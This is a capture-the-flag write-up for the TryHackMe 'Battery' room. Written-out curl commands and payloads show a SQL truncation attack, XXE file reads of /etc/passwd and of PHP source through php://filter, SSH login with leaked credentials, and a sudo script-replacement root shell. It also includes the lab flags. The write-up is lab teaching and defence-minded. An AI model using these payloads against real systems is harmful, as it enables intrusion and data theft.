---
tags:
  - CTF
  - TryHackMe
  - writeup
  - xxe
  - sql-truncation
  - xxe-file-read
  - hardcoded-creds
  - sudo-abuse
  - python-hijack
  - binary-analysis
  - php-source-leak
difficulty: Medium
platform: TryHackMe
date: 2026-05-04
status: Pwned ✅
flags:
  base: THM{6f7e4dd134e19af144c88e4fe46c67ea}
  user: THM{20c1d18791a246001f5df7867d4e6bf5}
  root: THM{db12b4451d5e70e2a177880ecfe3428d}
---

# Battery — TryHackMe

---

## Summary

Battery is a web-based CTF targeting an electricity bill portal ("Bank of ABC DEF") running on Apache 2.4.7 with PHP 5.5.9. Initial enumeration reveals a leaked ELF binary (`report`) containing an internal user list and the admin email `admin@bank.a`. A SQL truncation attack exploiting a `maxlength` discrepancy between the registration form (12 chars) and login form (14 chars) grants admin access. The `forms.php` page is vulnerable to XML External Entity (XXE) injection, which is used to exfiltrate the PHP source of `acc.php` via a `php://filter` wrapper, revealing hardcoded SSH credentials for user `cyber`. Privilege escalation is achieved by replacing a root-owned Python script (`run.py`) that `cyber` can execute via `sudo` without a password, leveraging directory ownership to delete and recreate the file.

---

## Flags

| Flag | Value |
|------|-------|
| Base flag | `THM{6f7e4dd134e19af144c88e4fe46c67ea}` |
| User flag | `THM{20c1d18791a246001f5df7867d4e6bf5}` |
| Root flag | `THM{db12b4451d5e70e2a177880ecfe3428d}` |

---

## Enumeration

```
<IP>    battery.thm
```

```bash
nmap -p- -Pn --min-rate 5000 <IP>
# PORT   STATE SERVICE
# 22/tcp open  ssh        OpenSSH 6.6.1p1 Ubuntu 2ubuntu2
# 80/tcp open  http       Apache httpd 2.4.7 ((Ubuntu))
```

```bash
gobuster dir -u http://battery.thm -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt -t 50
# index.html       (200) [406 bytes]
# register.php     (200) [715 bytes]
# admin.php        (200) [663 bytes]
# scripts/         (301)
# forms.php        (200) [2334 bytes]
# report           (200) [16912 bytes]  ← ELF binary
# logout.php       (302) → admin.php
# dashboard.php    (302) → admin.php
# acc.php          (200)
```

Key findings from web recon:
- `admin.php`: Login form with `maxlength="14"`
- `register.php`: Registration form with `maxlength="12"` and bank name field (ABC or DEF)
- `forms.php`: Contains client-side JavaScript building raw XML from user input and POSTing it back to itself
- `report`: 16KB file with no extension

---

## Step 1 — Binary Analysis: Extracting User List from `report`

```bash
curl -s http://battery.thm/report -o report
file report
# report: ELF 64-bit LSB pie executable, x86-64
strings report | grep -E "@|user|admin|password|guest"
```

The binary is a management console for the bank application. Key strings extracted:

| Finding | Value |
|---------|-------|
| Admin email | `admin@bank.a` |
| Default user | `guest` |
| User list | `support@bank.a`, `contact@bank.a`, `cyber@bank.a`, `admins@bank.a`, `sam@bank.a`, `admin0@bank.a`, `super_user@bank.a`, `control_admin@bank.a`, `it_admin@bank.a` |

> [!tip] **Always Pull Down Unknown File Types**
> A file served with no extension and an unusual size is worth downloading and inspecting. `file` and `strings` are your first two commands. Binaries left on web servers frequently contain hardcoded credentials, user lists, and internal paths.

---

## Step 2 — SQL Truncation Attack on Registration

The registration form enforces `maxlength="12"` client-side, while the login form allows `maxlength="14"`. The target admin username `admin@bank.a` is exactly 12 characters. This is a textbook SQL truncation setup: if the database column is defined as `VARCHAR(12)` or similar, inserting a longer string causes MySQL to silently truncate it after storing.

```bash
# Register as "admin@bank.a" + padding + junk character (bypasses client-side maxlength via curl)
curl -s -X POST http://battery.thm/register.php \
  -d 'uname=admin%40bank.a%20%20%20%20%20%20%20x&bank=ABC&password=hacked123&btn='
# Response: "Registered successfully!"
```

```bash
# Login as admin@bank.a with our password
curl -s -X POST http://battery.thm/admin.php \
  -d 'uname=admin%40bank.a&password=hacked123&btn=' -c cookies.txt -v
# 302 redirect to dashboard.php — we're in as admin
```

> [!note] **SQL Truncation Attacks**
> When a registration form and login form have different `maxlength` values, check for SQL truncation. MySQL in certain configurations silently truncates input that exceeds the column width and strips trailing spaces. By registering `admin@bank.a       x`, MySQL stores `admin@bank.a`, creating a duplicate admin account with an attacker-controlled password. The key indicator is a length mismatch between registration and login fields for the same data.

---

## Step 3 — XXE on forms.php: Leaking /etc/passwd

The `forms.php` page builds XML client-side and posts it to the server. The `<search>` element is reflected in the error response ("Sorry, account number X is not active!"), making it the injection point.

```bash
curl -s -b cookies.txt -X POST http://battery.thm/forms.php \
  -H "Content-Type: text/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <name>test</name>
  <search>&xxe;</search>
</root>'
# Returns contents of /etc/passwd in the error message
```

Users with login shells:

| User | UID | Shell |
|------|-----|-------|
| root | 0 | /bin/bash |
| cyber | 1000 | /bin/bash |
| yash | 1002 | /bin/bash |

> [!warning] **XXE Injection Point Identification**
> When testing XXE, confirm which XML element gets reflected in the response before injecting entities. In this case, `<name>` was not reflected but `<search>` was. Injecting the entity into the wrong element returns nothing useful despite the vulnerability being present.

---

## Step 4 — XXE with PHP Filter: Exfiltrating acc.php Source Code

Direct file reads via XXE break when the file contains PHP tags (they conflict with XML parsing). The `php://filter` wrapper with base64 encoding solves this.

```bash
curl -s -b cookies.txt -X POST http://battery.thm/forms.php \
  -H "Content-Type: text/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=acc.php">
]>
<root>
  <name>test</name>
  <search>&xxe;</search>
</root>'
# Returns base64-encoded PHP source
```

```bash
echo "<base64_output>" | base64 -d
```

Critical findings in the decoded `acc.php`:

```php
//MY CREDS :- cyber:super#secure&password!
```

The file also reveals a restricted command execution feature that only allows the exact strings `id` and `whoami`. Anything else triggers "RCE Detected!" and destroys the session. This is a dead end for web-based RCE.

> [!important] **php://filter for XXE Source Code Leaks**
> When XXE can read files but PHP source comes back blank or breaks the parser, use `php://filter/convert.base64-encode/resource=<file>`. This encodes the entire file as base64 before the XML parser sees it, avoiding conflicts with `<?php` tags. Always decode the output and look for comments, credentials, and logic flaws.

---

## Step 5 — SSH as cyber and Base Flag

```bash
ssh cyber@<IP>
# Password: super#secure&password!
```

```bash
cat ~/flag1.txt
# THM{6f7e4dd134e19af144c88e4fe46c67ea}
```

---

## Step 6 — Privilege Escalation: sudo Python Script Replacement

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/python3 /home/cyber/run.py
```

The script `run.py` is owned by root and unreadable by `cyber`:

```bash
ls -la /home/cyber/run.py
# -rwx------ 1 root root 349 Nov 15  2020 /home/cyber/run.py
```

However, `cyber` owns the `/home/cyber/` directory. Directory ownership controls file creation and deletion, not file ownership. This means we can delete the root-owned file and replace it with our own.

```bash
# Move the original out of the way
mv /home/cyber/run.py /home/cyber/run.py.bak

# Create a malicious replacement
echo 'import os; os.system("/bin/bash")' > /home/cyber/run.py

# Execute with sudo — root shell
sudo /usr/bin/python3 /home/cyber/run.py
```

```bash
cat /home/yash/flag2.txt
# THM{20c1d18791a246001f5df7867d4e6bf5}

cat /root/root.txt
# THM{db12b4451d5e70e2a177880ecfe3428d}
```

> [!tip] **Directory Ownership Trumps File Ownership**
> On Linux, the ability to delete or rename a file is controlled by the parent directory's permissions, not the file's own permissions. If you own the directory, you can `mv` or `rm` a root-owned file out of the way and replace it with your own. This is a common privesc vector when `sudo` rules point to scripts in user-writable directories.

---

## Attack Chain Summary

```
Gobuster → /report (ELF binary on web server)
  → strings → admin@bank.a + full user list
→ SQL truncation on register.php (maxlength 12 vs 14)
  → Duplicate admin@bank.a account with attacker password
→ Admin session on dashboard
→ XXE in forms.php (<search> element reflected)
  → file:///etc/passwd → user enumeration (cyber, yash)
  → php://filter → base64 leak of acc.php source
    → Hardcoded creds: cyber:super#secure&password!
→ SSH as cyber → flag1.txt (base flag)
→ sudo -l → (root) NOPASSWD: python3 /home/cyber/run.py
  → Directory ownership allows file replacement
  → mv run.py → replace with os.system("/bin/bash")
  → sudo python3 run.py → root shell
→ /home/yash/flag2.txt (user flag)
→ /root/root.txt (root flag)
```

---

## Key Concepts

**SQL Truncation Attacks**

SQL truncation exploits database behavior where input exceeding a column's defined length is silently truncated. When MySQL operates in non-strict mode, it also strips trailing whitespace. An attacker registers a username like `admin@bank.a       x` (admin + spaces + junk). The database truncates this to `admin@bank.a` on insert, creating a duplicate entry with an attacker-controlled password. The attack depends on three conditions: non-strict SQL mode, a `VARCHAR` column shorter than the submitted input, and no unique constraint check after truncation. The client-side `maxlength` mismatch between forms is the tell, but the real vulnerability is server-side failure to validate or enforce column-width constraints before insertion.

**XML External Entity (XXE) Injection**

XXE exploits XML parsers that process external entity declarations. When user-controlled XML is parsed without disabling external entities, an attacker can define a `DOCTYPE` with an `ENTITY` referencing `file://` URIs or `php://` wrappers. The parser resolves the entity and includes the file contents in the parsed document. In this room, the application reflected parsed XML values in error messages, making it a classic in-band XXE. The fix is to disable external entity processing in the XML parser (`libxml_disable_entity_loader(true)` in PHP) and validate/sanitize XML input server-side.

**PHP Filter Wrappers for Source Code Disclosure**

The `php://filter` wrapper allows reading PHP files through the PHP stream system with optional encoding. By specifying `convert.base64-encode` as a filter, the file contents are base64-encoded before being returned, which prevents PHP tags from being executed or from breaking XML/HTML parsers. This technique is critical for XXE and LFI scenarios where raw PHP source would be invisible (executed server-side) or would break the transport format.

**Directory vs. File Permissions in Linux**

Linux permission checks for file deletion and renaming happen at the directory level, not the file level. The write bit on a directory grants the ability to create, delete, and rename entries within it. A user who owns a directory can `mv` or `rm` any file inside it regardless of that file's owner or permissions. This creates a privesc vector when `sudo` rules reference scripts located in user-writable directories: the user cannot modify the script's contents but can replace the entire file. The `sticky bit` (`+t`) on a directory prevents this by restricting deletion to the file's owner, but it was not set here.

**Hardcoded Credentials in Source Code**

Developer comments containing credentials are a persistent vulnerability. In this room, the comment `//MY CREDS :- cyber:super#secure&password!` was embedded directly in `acc.php`. This is only exploitable because XXE allowed reading the source, but it reflects a broader pattern: credentials in source code survive code reviews, get committed to repositories, and persist in backups. The defense is secrets management (environment variables, vaults) and pre-commit hooks that scan for credential patterns.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `gobuster` | Web directory and file brute-forcing |
| `curl` | HTTP requests, form submissions, XXE payloads |
| `strings` | Extracting readable text from ELF binary |
| `file` | Identifying file types |
| `base64` | Decoding exfiltrated PHP source code |
| `ssh` | Remote shell access with leaked credentials |

---

## Lessons Learned

1. **Leaked binaries on web servers are goldmines.** The `report` file served on port 80 contained the admin email, a full user list, and default credentials. Always download and inspect files with unusual extensions or no extension at all. `file` and `strings` are your first two commands.

2. **Client-side length mismatches signal server-side truncation issues.** The difference between `maxlength="12"` on registration and `maxlength="14"` on login was the tell. Client-side restrictions are cosmetic. Always test form submissions with `curl` or Burp to bypass them, and watch for truncation behavior in the database layer.

3. **Identify the correct injection point before assuming failure.** The XXE payload initially appeared to fail because the entity was placed in `<name>` instead of `<search>`. Carefully reading the reflected output ("account number **test** is not active") revealed that `<search>` was the reflected field. A vulnerability can appear absent when you're simply injecting in the wrong location.

4. **Directory ownership is the permission that matters for file replacement.** The privesc here did not require writing to a root-owned file. It required deleting it and creating a new one. If you own the directory, you control the namespace. Always check directory ownership when `sudo` rules reference scripts in home directories.

5. **Restricted command execution features are often bypassable through other vectors.** The `acc.php` command panel only allowed `id` and `whoami`, but the real value was the hardcoded credentials in the same file. Do not fixate on the obvious attack surface when source code review reveals a simpler path.

---

*TryHackMe — Battery | Pwned*
